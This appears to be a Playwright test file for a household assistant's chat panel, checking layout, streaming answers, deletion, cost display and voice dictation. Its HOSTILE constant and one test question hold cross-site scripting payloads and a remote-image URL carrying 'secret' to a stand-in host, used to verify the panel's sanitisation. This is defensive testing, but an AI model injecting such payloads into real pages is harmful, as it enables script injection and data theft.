"""The "Assistant" page and its dialog in Chrome, with a fake `hass`.

    python tests/frontend/check_panel.py SCREENSHOT_FOLDER [NAME]

Needs Google Chrome and the `playwright` package. NAME (for example `390-light`) runs one screen only.
"""

from __future__ import annotations

import asyncio
from pathlib import Path
import re
import sys

from browser import (
    ALL_OFF,
    CUT,
    SILENT,
    SPY_AUDIO,
    SPY_MICROPHONE,
    VISIBILITY,
    Finger,
    Speech,
    Transcription,
    ask,
    choose_files,
    done,
    fits,
    in_pieces,
    launch,
    names_nobody,
    photo,
    png,
    recording,
    scrolls_into_view,
    text,
)
from fake_backend import API, UNREACHABLE, FakeBackend
from playwright.async_api import Browser, Locator, Page, Route, async_playwright, expect

HOSTILE = """## Hello <img src=x onerror="window.hit=1">

<script>window.hit=2</script>
<iframe src="javascript:window.hit=3"></iframe>

- [press here](javascript:window.hit=4)
- [data](data:text/html,<script>window.hit=5</script>)
- ![photo](https://spy.example/?q=secret)
- <a href="javascript:window.hit=6" onclick="window.hit=7">link</a>
- [good" onmouseover="window.hit=8](https://example.com/a?b=1&c="x")

`</code><script>window.hit=9</script>`

| <b>a</b> | b |
|---|---|
| <svg onload="window.hit=10"> | ok |
"""
ANSWER = """The filters were changed on **12 March 2026** by Alex.

1. Switch the machine off at the panel
2. Open the door, there are two filters:
   - *supply*, class F7
   - *extract*, class G4
3. Put it back with the arrow pointing inwards

| Date | Job | Cost |
|---|---|---|
| 12/03/2026 | New filters | 38 € |
| 02/09/2025 | Grilles cleaned | 0 € |

The sensor is `sensor.ventilation_filter_days`; sensor.name_of_the_sensor stays whole.
The spare part is on [this page](https://example.com/filters)."""
OPERATION = "0a0a0a0a-1111-2222-3333-444444444444"
A, B = "a0000000-0000-4000-8000-000000000000", "b0000000-0000-4000-8000-000000000000"
CHAT = """document.querySelector('household-assistant-panel').shadowRoot
  .querySelector('household-assistant-chat').shadowRoot"""
WELCOME = "What would you like to know?"
HOW_TO = "Hold the microphone while you talk, then release."
OPEN_POPUP = """async () => {
  const { openPopup, newChat } = await import('/www/bar.js');
  const origin = { getBoundingClientRect: () => new DOMRect(0, 0, innerWidth, innerHeight), dispatchEvent() {},
    release() {}, resumed() {} };
  openPopup(origin, newChat(), window.hass); }"""


def conversations_list(page: Page, narrow: bool) -> Locator:
    return (page.get_by_role("dialog", name="Conversations") if narrow
            else page.get_by_role("complementary", name="Conversations"))


async def open_conversation(page: Page, narrow: bool, title: str) -> None:
    if narrow:
        await page.get_by_role("button", name="Conversations", exact=True).click()
    await conversations_list(page, narrow).get_by_role("listitem").filter(
        has_text=title).get_by_role("button").first.click()


async def new_conversation(page: Page) -> None:
    await page.get_by_role("button", name="New conversation").click()
    await expect(page.get_by_role("article")).to_have_count(0)


def reset(backend: FakeBackend) -> None:
    backend.pause, backend.go_ahead, backend.conversations = 0.0, None, {}
    backend.deleted, backend.stubborn, backend.proposals = set(), {}, []


def screenshots(page: Page, folder: Path, prefix: str):
    async def shoot(what: str) -> None:
        await page.wait_for_timeout(150)
        await fits(page)
        await names_nobody(page)
        await page.screenshot(path=folder / f"{prefix}-{what}.png")

    return shoot


async def fresh_page(page: Page) -> tuple[Page, list[str]]:
    """Another tab on the same address, without the fake clock and spies of the check before."""
    page = await page.context.new_page()
    errors: list[str] = []
    page.on("pageerror", lambda e: errors.append(str(e)))
    return page, errors


async def check_tour(page: Page, backend: FakeBackend, name: str, folder: Path) -> None:
    shoot = screenshots(page, folder, name)
    narrow = name.startswith("390")
    send = page.get_by_role("button", name="Send", exact=True)
    microphone = page.get_by_role("button", name="Hold to talk")
    working = page.locator(".assistant .activity")
    await expect(page.get_by_role("heading", name=WELCOME)).to_be_visible()
    await expect(page.get_by_text("Everyone at home can see what you save.")).to_be_visible()
    # One button only: the microphone until there is something to send.
    await expect(send).to_be_hidden()
    await expect(microphone).to_be_visible()
    await expect(page.get_by_role("button", name="Did anyone come by last night?")).to_be_visible()

    # The box: one whole line when it opens, then as tall as the text, even turning the phone.
    area = page.get_by_role("textbox", name="Message")

    async def height() -> float:
        await page.wait_for_timeout(80)
        return (await area.bounding_box())["height"]

    upright = page.viewport_size
    turned = {"width": upright["height"], "height": upright["width"]}
    assert await height() == 48
    await area.fill("A long text that needs several lines when the screen is a narrow one. " * 2)
    tall = await height()
    await page.set_viewport_size(turned)
    wide = await height()
    assert (48 < wide < tall) if narrow else (48 <= tall <= wide), (tall, wide)
    await page.set_viewport_size(upright)
    assert await height() == tall
    await area.fill("line\n" * 30)
    assert await height() == 8 * 24 + 24
    await expect(microphone).to_be_hidden()
    await expect(send).to_be_enabled()
    # Whoever has the focus on the button that disappears finds it on the one that takes its place.
    await send.focus()
    await area.evaluate("(a) => { a.value = ''; a.dispatchEvent(new Event('input')); }")
    await expect(microphone).to_be_focused()
    await expect(send).to_be_hidden()
    assert await height() == 48

    # Tidy-up: apply (can be undone), entry changed meanwhile, ignore.
    proposals = page.get_by_role("region", name="To review")
    await expect(proposals).to_contain_text("To review (3)")
    assert await page.evaluate(f"{CHAT}.querySelector('.scroller').scrollTop") == 0
    await shoot("1-empty")
    await proposals.get_by_text("What changes").click()
    await expect(proposals.get_by_role("definition")).to_have_text(
        ["(empty)", "<i>attic</i>", "air", "air, filters", "Class F7 and G4."])
    await expect(proposals.get_by_role("term")).to_have_text(
        ["Ventilation filters, place", "Ventilation filters, keywords", "Ventilation filters, text added at the end"])
    await expect(proposals.get_by_text("Why: They are about the same machine.")).to_be_visible()
    await proposals.scroll_into_view_if_needed()
    await shoot("1b-proposals")
    await proposals.get_by_role("button", name="Apply: Merge").click()
    await expect(proposals.get_by_role("button", name="Undo: Merge")).to_be_visible()
    await proposals.get_by_role("button", name="Apply: Link").click()
    await expect(proposals.get_by_role("alert")).to_contain_text("the suggestion is no longer valid")
    await expect(proposals.get_by_role("button", name="Link")).to_have_count(0)
    await expect(proposals).to_contain_text("To review (1)")
    await proposals.get_by_role("button", name="Ignore: Note").click()
    await expect(proposals).to_contain_text("To review (0)")
    await expect(proposals.get_by_text("Note the due date")).to_have_count(0)
    await shoot("1c-decided")

    # Attachment, answer in pieces, entry saved and undone.
    await choose_files(page, page.get_by_role("button", name="Add a photo or PDF"), png("boiler plate.png"),
                       {"name": "manual of the ventilation unit.pdf", "mimeType": "application/pdf",
                        "buffer": b"%PDF-1.7"})
    await expect(page.get_by_role("button", name="Remove boiler plate.png")).to_be_visible()
    await expect(page.get_by_text("Loading…")).to_have_count(0)
    await expect(page.get_by_role("heading", name="2 files ready. What now?")).to_be_visible()
    await shoot("2-draft")
    await page.get_by_role("button", name="Type", exact=True).click()
    await expect(area).to_be_focused()
    await expect(page.get_by_role("button", name="Remove boiler plate.png")).to_be_visible()
    backend.events = [
        ("tool", {"name": "search_archive"}), *in_pieces(ANSWER),
        ("operation", {"id": OPERATION, "summary": "Ventilation filters: change recorded", "recipe_id": 7}), done(2)]
    backend.go_ahead = asyncio.Event()
    await ask(page, "When did I change the filters?")
    await expect(working).to_have_text("Searching what we saved")
    await expect(page.get_by_role("button", name="Stop the answer")).to_be_visible()
    await expect(microphone).to_be_hidden()
    await shoot("3-working")
    backend.go_ahead.set()
    await expect(page.get_by_role("table")).to_be_visible()
    await expect(working).to_have_count(0)
    await expect(microphone).to_be_visible()
    await expect(page.get_by_role("status")).to_contain_text("12 March 2026")
    assert backend.requests[-1][2]["Accept-Language"] == "en"
    await shoot("4-answer")
    open_recipe = page.get_by_role("button", name="Open recipe: Ventilation")
    await expect(open_recipe).to_be_visible()
    await page.get_by_role("button", name="Undo: Ventilation").click()
    await expect(page.get_by_text("Undone", exact=True)).to_be_visible()
    await expect(open_recipe).to_have_count(0)
    await expect(page.get_by_role("button", name="Undo: Ventilation")).to_have_count(0)

    # Hostile message: no code runs, no remote image loads.
    backend.go_ahead = None
    backend.events = [*in_pieces(HOSTILE, 7), done(4)]
    await ask(page, "<img src=x onerror=window.hit=99> test")
    await expect(page.get_by_role("status")).to_contain_text("Hello")
    result = await page.evaluate(f"""() => {{ const r = {CHAT};
      return {{ hit: window.hit ?? null,
        forbidden: r.querySelectorAll('.text :is(img,script,iframe,svg,style,object)').length,
        handlers: [...r.querySelectorAll('.text *')].flatMap(n => [...n.attributes]).filter(a => /^on/.test(a.name)).length,
        links: [...r.querySelectorAll('.text a')].map(a => a.protocol) }}; }}""")
    assert result["hit"] is None and not result["forbidden"] and not result["handlers"], result
    assert set(result["links"]) == {"https:"}, result
    await shoot("5-hostile")

    # While it works one phrase at a time is visible: no half text, footage or saved entries.
    backend.events = [
        ("waiting", {"seconds": 16}), ("waiting", {"seconds": 24}), text("Half a sentence of the fir"),
        ("fallback", {"provider": "google", "model": "gemini-helium", "reason": "quota", "restart": True,
                      "rejected_keys": []}),
        ("operation", {"id": "op-9", "summary": "Meter: place noted"}),
        ("tool", {"name": "entity_history"}), text("The meter is "), text("in the cellar."), done(5)]
    backend.pause, backend.go_ahead = 0.3, asyncio.Event()
    await ask(page, "Where is the meter?")
    await expect(working).to_have_text("This needs a little longer")
    await expect(page.get_by_role("button", name="Stop the answer")).to_be_enabled()
    await shoot("6-waiting")
    # The phrases seen, and whether anything else appeared meanwhile.
    await page.evaluate(f"""() => {{ window.seen = []; const r = {CHAT}.querySelector('.messages');
      const look = () => {{ const n = r.lastElementChild; window.seen.push(n.innerText.trim() + (n.children.length > 1 ? '+' : '')); }};
      look(); window.spy = new MutationObserver(look); window.spy.observe(r, {{ childList: true }}); }}""")
    backend.go_ahead.set()
    await expect(page.locator(".assistant .text").last).to_have_text("The meter is in the cellar.")
    seen = await page.evaluate("window.seen")
    assert seen[:-1] == ["This needs a little longer", "Writing the answer", "Taking a moment more",
                         "Looking at what happened", "Writing the answer"], seen
    await expect(page.get_by_role("button", name="Undo: Meter")).to_be_visible()
    await expect(page.get_by_text("Half a sentence")).to_have_count(0)
    backend.pause, backend.go_ahead = 0.0, None

    # Stop.
    backend.events = [text("I start answering"), ("error", {"message": "x", "code": "interrupted"})]
    backend.go_ahead = asyncio.Event()
    before = len(backend.stopped)
    await area.fill("Long question")
    # The second tap of a double tap on "Send" does not stop the answer.
    box = await send.bounding_box()
    x, y = box["x"] + box["width"] / 2, box["y"] + box["height"] / 2
    if narrow:
        await page.touchscreen.tap(x, y)
        await page.touchscreen.tap(x, y)
    else:
        await page.mouse.dblclick(x, y)
    await expect(working).to_have_text("Writing the answer")
    await page.wait_for_timeout(900)
    assert len(backend.stopped) == before
    await expect(page.get_by_text("I start answering")).to_have_count(0)
    await page.get_by_role("button", name="Stop the answer").click()
    # The fake server does not stop on its own: it is left to finish.
    while len(backend.stopped) == before:
        await page.wait_for_timeout(20)
    backend.go_ahead.set()
    # Once stopped, what had arrived is visible.
    await expect(page.locator(".assistant .text").last).to_have_text("I start answering")
    await expect(page.get_by_text("Answer stopped.", exact=True)).to_be_visible()
    await expect(microphone).to_be_visible()
    backend.go_ahead = None

    # Server off: the message stays and can be sent again.
    backend.down = True
    await ask(page, "Message with the server off")
    await expect(page.locator(".outcome", has_text=UNREACHABLE)).to_be_visible()
    await shoot("7-off")
    backend.down = False
    backend.events = [text("Here I am again."), done(8)]
    await page.locator(".outcome").get_by_role("button", name="Try again").click()
    await expect(page.get_by_text("Here I am again.").first).to_be_visible()

    # Connection cut half-way: the chat attaches again on its own and shows the whole answer.
    backend.cut = True
    backend.go_ahead = asyncio.Event()
    backend.events = [text("Half an ans"), text("wer, then whole."), done(10)]
    await ask(page, "Cut")
    await expect(page.get_by_text("Half an ans")).to_have_count(0)
    while not backend.calls("GET", f"/conversations/{next(iter(backend.conversations))}/stream"):
        await page.wait_for_timeout(50)
    await expect(working).to_have_text("Writing the answer")
    backend.go_ahead.set()
    backend.go_ahead = None
    await expect(page.locator(".assistant .text").last).to_have_text("Half an answer, then whole.")
    await expect(page.get_by_text("Cut", exact=True)).to_be_visible()
    await expect(microphone).to_be_visible()

    # Cameras: thumbnails, enlarged picture, clip already deleted.
    clip, picture = "a" * 32, "b" * 32
    backend.media = {picture: ("image/png", photo())}
    common = {"camera": "cam-front-door", "start": "2026-05-24T01:13:00Z", "end": None}
    backend.events = [
        ("tool", {"name": "camera_events"}),
        ("media", {"id": clip, "type": "clip", "label": "person", **common}),
        ("media", {"id": picture, "type": "image", "label": "", **common}),
        text("Someone came by at 01:13."), done(12)]
    await ask(page, "Who came by last night?")
    video = page.get_by_role("button", name="Watch the video: Front door, May 24")
    await expect(video).to_be_visible()
    await video.scroll_into_view_if_needed()
    await expect(video).to_contain_text("Picture no longer available")
    await expect(page.locator(".frame img")).to_have_count(1)
    await shoot("8-cameras")
    await page.get_by_role("button", name="Enlarge: Front door").click()
    viewer = page.get_by_role("dialog", name="Camera")
    await expect(viewer.get_by_role("img")).to_be_visible()
    await shoot("9-viewer")
    await page.go_back()
    await expect(viewer).to_have_count(0)
    await video.click()
    await expect(viewer).to_contain_text("The recorder has already deleted this video.")
    await page.keyboard.press("Escape")
    await expect(viewer).to_have_count(0)
    await expect(page.get_by_text("Someone came by at 01:13.").first).to_be_visible()

    # List, keyboard and return after a reload.
    if narrow:
        await page.get_by_role("button", name="Conversations").click()
        await expect(page.get_by_role("dialog", name="Conversations")).to_be_visible()
        await shoot("10-list")
        await page.keyboard.press("Escape")
        await expect(page.get_by_role("dialog")).to_have_count(0)
    await page.get_by_role("button", name="New conversation").click()
    await expect(area).to_be_focused()
    # An example leaves at the first tap, without taking away what was being written.
    await area.fill("half a note")
    backend.events = [text("Two hundred kWh."), done(2)]
    count = len(backend.sent())
    example = "How much electricity did we use this month?"
    await page.get_by_role("button", name=example).click()
    await expect(page.get_by_text("Two hundred kWh.").first).to_be_visible()
    assert backend.sent()[count:] == [{"text": example, "attachments": []}]
    await expect(area).to_have_value("half a note")
    await area.fill("")
    await open_conversation(page, narrow, "When did I change the filters?")
    await expect(page.get_by_role("table").first).to_be_visible()
    await page.wait_for_timeout(300)
    await page.reload()
    await expect(page.get_by_role("table").first).to_be_visible()
    if not narrow:
        backend.events = [text("From the keyboard."), done(12)]
        await area.fill("line one")
        await area.press("Shift+Enter")
        await area.press_sequentially("line two")
        await area.press("Enter")
        await expect(page.get_by_text("From the keyboard.").first).to_be_visible()

    # Page opened with the server off.
    backend.down = True
    await page.reload()
    await expect(page.get_by_role("alert")).to_contain_text(UNREACHABLE)
    await shoot("11-notice")
    backend.down = False
    await page.get_by_role("alert").get_by_role("button", name="Try again").click()
    await expect(page.get_by_role("alert")).to_have_count(0)


async def check_deletion(page: Page, backend: FakeBackend, name: str, folder: Path) -> None:
    """Deleting conversations: from the list on the side or in the drawer; by finger, mouse and keyboard."""
    narrow = name.startswith("390")
    reset(backend)
    shoot = screenshots(page, folder, f"{name}-delete")
    titles = ["Ventilation filters, when did I change them the last time?", "Bill of November",
              "Noise from the heat pump", "Bread recipe", "Washing machine error code", "Heating engineer"]
    for n, title in enumerate(titles, 1):
        backend.add_conversation(f"{n}0000000-0000-4000-8000-000000000000", title,
                                 updated=f"2026-05-2{4 - n // 2}T10:0{n}:00Z")
    ids = list(backend.conversations)
    await page.reload()
    question = page.get_by_role("alertdialog", name="Delete this conversation?")
    drawer = page.get_by_role("dialog", name="Conversations")
    side = conversations_list(page, narrow)
    rows = side.get_by_role("listitem")
    area = page.get_by_role("textbox", name="Message")
    yes, no = (page.get_by_role("button", name=n, exact=True) for n in ("Delete", "Cancel"))

    def bin_of(number: int) -> Locator:
        return side.get_by_role("button", name=f"Delete: {titles[number]}", exact=True)

    def entry(number: int) -> Locator:
        return rows.filter(has_text=titles[number]).get_by_role("button").first

    async def open_drawer() -> None:
        if narrow:
            await page.get_by_role("button", name="Conversations", exact=True).click()
            await expect(drawer).to_be_visible()

    async def opacity(number: int) -> str:
        return await bin_of(number).evaluate("(n) => getComputedStyle(n).opacity")

    # One is open, then the list: the bin is easy to touch, and with a mouse it appears only where needed.
    await open_drawer()
    await expect(rows).to_have_count(6)
    await entry(1).click()
    await expect(page.get_by_text("Question: Bill of November")).to_be_visible()
    await open_drawer()
    size = await bin_of(0).bounding_box()
    assert size["width"] >= 44 and size["height"] >= 44, size
    if narrow:
        assert [await opacity(n) for n in range(6)] == ["1"] * 6
    else:
        await page.mouse.move(700, 400)
        assert await opacity(0) == "0"
        await entry(0).hover()
        assert await opacity(0) == "1"
        await page.mouse.move(700, 400)
        await entry(0).focus()
        assert await opacity(0) == "1"
    await shoot("1-list")

    # Three ways to change one's mind: the drawer stays open and the focus goes back to the bin.
    address = page.url
    for way in ("Cancel", "Esc", "back"):
        await bin_of(2).click()
        await expect(question).to_be_visible()
        await expect(no).to_be_focused()
        await expect(question).to_contain_text("What was saved stays in the archive.")
        if way == "Cancel":
            await shoot("2-question")
            await no.click()
        elif way == "Esc":
            await page.keyboard.press("Escape")
        else:
            await page.go_back()
        await expect(question).to_have_count(0)
        await expect(bin_of(2)).to_be_focused()
        await expect(side).to_be_visible()
        await page.wait_for_timeout(100)
        assert page.url == address
    assert not backend.deleted

    # One that is not open, from the keyboard: the open one stays, the focus goes to the next row.
    await bin_of(2).focus()
    await page.keyboard.press("Enter")
    await expect(no).to_be_focused()
    await page.keyboard.press("Tab")
    await expect(yes).to_be_focused()
    await page.keyboard.press("Enter")
    await expect(rows).to_have_count(5)
    await expect(entry(3)).to_be_focused()
    assert backend.deleted == {ids[2]}
    await expect(entry(1)).to_have_attribute("aria-current", "true")

    # Error: the row stays, with the reason. The next attempt works.
    backend.down = True
    await bin_of(3).click()
    await yes.click()
    await expect(rows.filter(has_text="Bread recipe").get_by_role("alert")).to_contain_text(UNREACHABLE)
    await expect(bin_of(3)).to_be_focused()
    await shoot("3-error")
    backend.down = False
    # Meanwhile another window deleted it: that is not an error.
    del backend.conversations[ids[3]]
    await bin_of(3).click()
    await yes.click()
    await expect(rows).to_have_count(4)
    await expect(side.get_by_role("alert")).to_have_count(0)

    # The open one: new conversation, and after a reload it does not open again.
    await bin_of(1).click()
    await yes.click()
    await expect(rows).to_have_count(3)
    if narrow:
        await expect(entry(4)).to_be_focused()
        await page.go_back()
        await expect(drawer).to_have_count(0)
    else:
        await expect(area).to_be_focused()
    await expect(page.get_by_role("heading", name=WELCOME)).to_be_visible()
    await page.reload()
    await expect(page.get_by_role("heading", name=WELCOME)).to_be_visible()

    # Open here and deleted elsewhere: the message does not leave, the reason is clear, nothing is created again.
    await open_drawer()
    await entry(5).click()
    await expect(page.get_by_text("Question: Heating engineer")).to_be_visible()
    del backend.conversations[ids[5]]
    backend.deleted.add(ids[5])
    await ask(page, "And how much was it?")
    await expect(page.locator(".outcome", has_text="it was deleted")).to_be_visible()
    assert ids[5] not in backend.conversations
    await shoot("4-deleted-elsewhere")

    # All: one is answering, one fails, the others go. Each one tells its own.
    for n in (6, 7, 8):
        backend.add_conversation(f"{n}0000000-0000-4000-9000-000000000000", f"Other {n}", [])
    backend.stubborn = {
        ids[0]: (409, "conversation_busy", "An answer is still arriving."),
        "60000000-0000-4000-9000-000000000000": (500, "internal_error", "Internal error of the server.")}
    await page.reload()
    await open_drawer()
    await expect(rows).to_have_count(5)
    delete_all = side.get_by_role("button", name="Delete all")
    all_question = page.get_by_role("alertdialog", name="Delete all 5 conversations?")
    await delete_all.click()
    await expect(all_question).to_contain_text("that one is kept")
    await shoot("5-all")
    await page.keyboard.press("Escape")
    await expect(delete_all).to_be_focused()
    assert len(backend.conversations) == 5
    await delete_all.click()
    await yes.click()
    await expect(side.get_by_text("3 conversations deleted. One was kept: its answer is still arriving. "
                                  "One was not deleted. Internal error of the server.")).to_be_visible()
    await expect(rows).to_have_count(2)
    await expect(side.get_by_role("alert")).to_have_count(2)
    await expect(entry(0)).to_be_focused()
    await shoot("6-left")
    backend.stubborn = {}
    await delete_all.click()
    await yes.click()
    await expect(side.get_by_text("2 conversations deleted.")).to_be_visible()
    await expect(side.get_by_text("Past conversations will appear here.")).to_be_visible()
    await expect(delete_all).to_have_count(0)
    assert not backend.conversations
    if narrow:
        await expect(page.get_by_role("button", name="Close the list")).to_be_focused()
        await page.keyboard.press("Escape")
        await expect(drawer).to_have_count(0)
        # The history entry of the drawer goes a moment later: a reload before that would keep the page.
        await page.wait_for_timeout(300)
    else:
        await expect(area).to_be_focused()


async def check_cost(page: Page, backend: FakeBackend, name: str, folder: Path) -> None:
    """The row of the cost: live figure, of the right chat, without moving anything and without announcements."""
    narrow = name.startswith("390")
    reset(backend)
    for key, title, cost in ((A, "First", 0.0004), (B, "Second", 0.2)):
        backend.add_conversation(key, title, cost=cost)
    await page.reload()
    row = page.get_by_text("Cost of this chat:")
    area = page.get_by_role("textbox", name="Message")

    async def open_chat(title: str) -> None:
        await open_conversation(page, narrow, title)
        await expect(page.get_by_text(f"Question: {title}", exact=True)).to_be_visible()

    async def tells(figure: str) -> None:
        await expect(row).to_have_text(f"Cost of this chat: {figure}")

    await page.get_by_role("button", name="New conversation").click()
    await expect(row).to_be_hidden()
    await open_chat("First")
    await tells("less than €0.001")
    await open_chat("Second")
    await tells("€0.200")

    # Live in chat B; meanwhile one moves to A, which must not change.
    backend.events = [("cost", {"cost": 0.212, "currency": "EUR"}), text("Done."),
                      ("cost", {"cost": 12.3456, "currency": "EUR"}), done(3)]
    backend.go_ahead = asyncio.Event()
    await ask(page, "How much?")
    await tells("€0.212")
    before = (await area.bounding_box(), await row.bounding_box())
    await open_chat("First")
    await tells("less than €0.001")
    backend.go_ahead.set()
    backend.go_ahead = None
    await page.wait_for_timeout(500)
    await tells("less than €0.001")
    await open_chat("Second")
    await tells("€12.346")
    assert await area.bounding_box() == before[0]
    assert (await row.bounding_box())["height"] == before[1]["height"]
    style = await row.evaluate(
        "n => [getComputedStyle(n).fontVariantNumeric, n.closest('[aria-live],[role=status],[role=alert]')]")
    assert style == ["tabular-nums", None], style
    await expect(page.get_by_role("status")).not_to_contain_text("Cost")

    # The currency is the one of the figure, not the one of the household.
    backend.events = [("cost", {"cost": 1.5, "currency": "USD"}), text("Done."), done(5)]
    await ask(page, "And in dollars?")
    await tells("$1.500")
    await fits(page)
    await page.screenshot(path=folder / f"{name}-cost.png")

    # The open one is deleted: new chat, no row.
    if narrow:
        await page.get_by_role("button", name="Conversations", exact=True).click()
    await conversations_list(page, narrow).get_by_role("button", name="Delete: Second", exact=True).click()
    await page.get_by_role("button", name="Delete", exact=True).click()
    await expect(page.get_by_role("heading", name=WELCOME)).to_be_attached()
    await expect(row).to_be_hidden()


async def check_dictation(page: Page, backend: FakeBackend, name: str, folder: Path) -> None:
    """Hold and talk, with the fake microphone of Chrome: releasing sends one message only."""
    narrow = name.startswith("390")
    reset(backend)
    backend.events = [text("I heard."), done(2)]
    fake = Transcription()
    await page.route(f"**{API}/transcription", fake)
    await page.wait_for_timeout(300)
    await page.reload()
    await expect(page.get_by_role("heading", name=WELCOME)).to_be_visible()
    await page.evaluate(SPY_MICROPHONE)
    area = page.get_by_role("textbox", name="Message")
    microphone = page.get_by_role("button", name="Hold to talk")
    stop = page.get_by_role("button", name="Stop and send")
    cancel = page.get_by_role("button", name="Cancel the recording")
    send = page.get_by_role("button", name="Send", exact=True)
    clock = page.get_by_role("timer")
    row = page.locator(".dictation")
    note = page.locator("form .note")
    finger = Finger(page, narrow)
    shoot = screenshots(page, folder, f"{name}-voice")

    async def record(seconds: float = 0.8) -> None:
        await finger.press(microphone)
        await expect(clock).to_be_visible()
        await page.wait_for_timeout(seconds * 1000)

    async def is_off() -> None:
        await expect(row).to_be_hidden()
        assert await page.evaluate(ALL_OFF)

    async def nothing_sent(written: str) -> None:
        await page.wait_for_timeout(200)
        await expect(area).to_have_value(written)
        assert len(backend.sent()) == sent, backend.sent()[sent:]

    sent = len(backend.sent())
    box = await microphone.bounding_box()
    assert box["width"] >= 52 and box["height"] >= 52, box

    # Press, talk, release: it leaves on its own, once, and the button does not move under the finger.
    fake.body, fake.go_ahead = {"text": " When does the plumber come? "}, asyncio.Event()
    node = await microphone.element_handle()
    await record(1.2)
    assert await page.evaluate("window.constraints.audio") == {
        "echoCancellation": True, "noiseSuppression": True, "autoGainControl": True, "channelCount": 1}
    assert await page.evaluate("window.vibrated") == [30]
    await expect(row).to_contain_text("Release to send")
    await expect(row).to_contain_text("Move your finger away to cancel")
    await expect(clock).to_have_text("0:01")
    await expect(cancel).to_be_hidden()
    await expect(page.get_by_role("status")).to_have_text("Recording.")
    assert await clock.evaluate("(n) => n.closest('[aria-live],[role=status],[role=alert]')") is None
    assert await microphone.bounding_box() == box
    assert await microphone.evaluate("(n, before) => n === before", node)
    await shoot("1-recording")
    await finger.lift()
    await expect(row).to_contain_text("Listening…")
    await expect(clock).to_be_hidden()
    await expect(cancel).to_be_visible()
    await expect(microphone).to_have_attribute("aria-disabled", "true")
    assert await page.evaluate(ALL_OFF) and await page.evaluate("window.asked") == 1
    await shoot("2-listening")
    fake.go_ahead.set()
    fake.go_ahead = None
    await expect(page.locator(".user .text")).to_have_text("When does the plumber come?")
    await expect(page.locator(".assistant .text")).to_have_text("I heard.")
    assert backend.sent()[sent:] == [{"text": "When does the plumber come?", "attachments": []}]
    await expect(area).to_have_value("")
    await expect(microphone).to_be_visible()
    assert 0.8 < fake.seconds() < 2.5 and len(fake.requests) == 1

    # What is said goes after what is already there, wherever the cursor is: the button was "Send" here,
    # so one starts talking and then writes.
    fake.body = {"text": "tomorrow morning"}
    await record()
    await area.evaluate(
        "(a) => { a.value = 'I call the engineer'; a.setSelectionRange(0, 0); a.dispatchEvent(new Event('input')); }")
    await expect(microphone).to_be_visible()
    await finger.lift()
    await expect(page.locator(".user .text").last).to_have_text("I call the engineer tomorrow morning")
    await expect(page.locator(".assistant .text")).to_have_count(2)
    sent = len(backend.sent())
    await new_conversation(page)

    # Moving the finger away cancels, on every side; coming back resumes.
    count = len(fake.requests)
    for x, y in ((-120, 0), (0, -120), (-70, -70)):
        await record()
        await finger.move(x, y)
        await expect(row).to_contain_text("Release to cancel")
        if x == -120:
            assert await microphone.bounding_box() == box
            await shoot("3-cancel")
        await finger.lift()
        await is_off()
    await expect(page.get_by_role("status")).to_have_text("Recording cancelled.")
    await nothing_sent("")
    await expect(note).to_be_hidden()
    assert len(fake.requests) == count
    fake.body = {"text": "I changed my mind"}
    await record()
    await finger.move(-120, 0)
    await expect(row).to_contain_text("Release to cancel")
    await finger.move(100, 0)
    await expect(row).to_contain_text("Release to send")
    await finger.lift()
    await expect(page.locator(".user .text")).to_have_text("I changed my mind")
    await expect(page.locator(".assistant .text")).to_have_count(1)
    sent = len(backend.sent())

    # A short tap sends nothing: it is explained, and it is not an error.
    count = len(fake.requests)
    await finger.press(microphone)
    await finger.lift()
    await expect(note).to_have_text(HOW_TO)
    assert "failure" not in await note.get_attribute("class")
    await shoot("4-tap")
    await finger.press(microphone)
    await expect(clock).to_be_visible()
    await finger.lift()
    await expect(note).to_have_text(HOW_TO)
    await page.wait_for_timeout(300)
    await is_off()

    # The permission comes when the button was already released: the microphone goes off at once.
    await page.evaluate("() => { window.asked = 0; window.wait = new Promise((r) => { window.grant = r; }); }")
    await finger.press(microphone)
    await expect(row).to_contain_text("One moment…")
    await page.wait_for_timeout(700)
    await finger.lift()
    await expect(note).to_have_text(HOW_TO)
    opened = await page.evaluate("window.streams.length")
    await page.evaluate("window.grant(); window.wait = null")
    await page.wait_for_function("(n) => window.streams.length > n", arg=opened)
    await page.wait_for_timeout(200)
    await is_off()
    await nothing_sent("")
    assert await page.evaluate("window.asked") == 1 and len(fake.requests) == count

    # Microphone denied, missing, busy.
    for error, message in (("NotAllowedError", "The microphone is blocked"),
                           ("NotFoundError", "I cannot find a microphone"),
                           ("NotReadableError", "Another application is using the microphone"),
                           ("TypeError", "I cannot start the recording")):
        await page.evaluate("(e) => { window.refuse = e; }", error)
        await finger.press(microphone)
        await expect(note).to_contain_text(message)
        await finger.lift()
        await expect(note).to_contain_text(message)
        await expect(row).to_be_hidden()
    await page.evaluate("window.refuse = null")

    # Gesture interrupted by the system, hidden page, microphone unplugged: what was said stays to be checked.
    await page.evaluate("""() => { window.recorders = []; const Real = window.MediaRecorder;
      window.MediaRecorder = class extends Real { constructor(...a) { super(...a); window.recorders.push(this); } }; }""")
    fake.body = {"text": "I stay here"}
    for how in ("gesture", "hidden", "unplugged"):
        await record()
        if how == "gesture":
            await finger.interrupt(microphone)
        elif how == "hidden":
            await page.evaluate(VISIBILITY, "hidden")
            await page.evaluate(VISIBILITY, "visible")
            await finger.lift()
        else:
            # "stop" on the track does not tell the recorder; a real unplugging does.
            await page.evaluate("""() => { const [t] = window.streams.at(-1).getAudioTracks();
              window.recorders.at(-1).stop(); t.stop(); }""")
            await expect(row).to_be_hidden()
            await finger.lift()
        await expect(note).to_have_text("Check the text and send it.")
        assert "failure" not in await note.get_attribute("class")
        await nothing_sent("I stay here")
        await is_off()
        await expect(send).to_be_enabled()
        # On a phone the keyboard does not open on its own.
        focused = await area.evaluate("(a) => a.getRootNode().activeElement === a")
        assert focused is not narrow, how
        if how == "gesture":
            await shoot("5-check")
        await area.fill("")
        await area.blur()

    # No words, and server in error: nothing leaves and what was written stays.
    for body, status, message in (
        ({"text": ""}, 200, "I heard no words."),
        ({"message": UNREACHABLE, "code": "server_unreachable"}, 503, f"I did not get the audio. {UNREACHABLE}")):
        fake.status, fake.body = status, body
        await record()
        await area.fill("already written")
        if not narrow:
            await page.keyboard.press("Enter")
        await finger.lift()
        await expect(note).to_have_text(message)
        assert "failure" in await note.get_attribute("class")
        await nothing_sent("already written")
        await area.fill("")
    fake.status = 200

    # Cancelled while it listens.
    count = len(fake.requests)
    fake.go_ahead = asyncio.Event()
    await record()
    async with page.expect_event("requestfailed"):
        await finger.lift()
        while len(fake.requests) == count:
            await page.wait_for_timeout(20)
        await cancel.click()
    fake.go_ahead.set()
    fake.go_ahead = None
